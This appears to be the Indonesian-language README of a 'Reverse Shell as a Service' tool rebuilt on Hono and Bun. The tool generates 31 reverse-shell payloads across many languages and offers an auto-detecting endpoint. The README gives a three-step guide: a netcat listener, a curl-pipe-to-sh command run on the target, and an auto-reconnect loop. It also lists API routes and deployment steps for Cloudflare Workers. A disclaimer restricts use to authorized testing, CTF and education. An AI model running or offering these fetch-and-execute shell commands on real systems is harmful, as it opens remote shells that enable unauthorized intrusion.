# Reverse Shell as a Service — Hono + Bun Edition

Rewrite of [lukechilds/reverse-shell](https://github.com/lukechilds/reverse-shell) ke **Hono (TypeScript)** dengan **Bun** sebagai runtime — ringan, super cepat, dan bisa dijalankan di **Cloudflare Workers**, Node.js, Deno, maupun Bun.

> ⚠️ **Disclaimer**: hanya untuk penetration testing yang sah, CTF, dan edukasi keamanan pada sistem yang Anda miliki atau punya izin tertulis.

## Fitur

- ⚡ **Hono** — framework web ultra-cepat, satu codebase untuk semua runtime (Bun/Node/Deno/Cloudflare edge).
- 🌐 **31 payload** dalam **14 bahasa/tool**: Bash (TCP/UDP/fd), Netcat (varian `-e`, `-c`, FIFO, SSL), Ncat, Socat (pty & SSL), Python 2/3 (TCP & PTY), PHP, Perl, Ruby, Node.js, PowerShell (TCP & UDP), Java, Lua, Go, OpenSSL, Awk, Telnet, CSH, Msfvenom.
- 🤖 **Auto-detect** seperti service aslinya: `curl https://host/IP:PORT | sh` akan mendeteksi interpreter yang tersedia di target dan memilih payload yang cocok.
- 📄 **Root ringan**: panduan 3 tahap dalam plain text, tanpa UI (nol bloat di bundel).
- 🔌 **JSON API**: `/api/payloads?ip=1.2.3.4&port=1337&lang=python`.

## Panduan 3 Tahap

```sh
# 1. Buka listener di mesin Anda
nc -l 1337

# 2. Di target (authorized), eksekusi output service ini
curl https://your-worker.workers.dev/10.10.10.10:1337 | sh

# 3. Shell connect back. Auto-reconnect:
while true; do curl https://your-worker.workers.dev/10.10.10.10:1337 | sh; sleep 5; done
```

## API

| Endpoint | Deskripsi |
|---|---|
| `GET /` | Panduan pakai 3 tahap (plain text) |
| `GET /<ip>:<port>` | Script auto-detect (raw text) — `curl … \| sh` |
| `GET /payload/:id?ip=&port=` | Payload mentah untuk satu bahasa |
| `GET /api/payloads?ip=&port=&lang=` | Semua payload dalam JSON |
| `GET /health` | Health check |

## Menjalankan

### Bun (utama, paling cepat)

```sh
bun install
bun run dev        # dev server dengan hot reload
```

### Node.js juga bisa

```sh
bun install
node --experimental-strip-types src/index.ts
```

### Cloudflare Workers

```sh
bun install
bunx wrangler dev      # uji lokal
bunx wrangler deploy   # deploy ke workers.dev
```

`wrangler.toml` sudah disertakan (`nodejs_compat_v2`). Atau hubungkan repo GitHub ini lewat Dashboard Cloudflare (Workers & Pages → Create → Import a repository) untuk auto-deploy tiap push.

## Struktur

```
src/
├── index.ts     # Routing Hono + panduan 3 tahap + endpoint RSaaS + JSON API
└── payloads.ts  # 31 template payload (tambahkan bahasa baru di sini)
```

Menambah bahasa baru cukup tambahkan satu entri `p(...)` di `src/payloads.ts` — API otomatis mengikutinya.

## Lisensi

MIT. Project asli oleh Luke Childs.
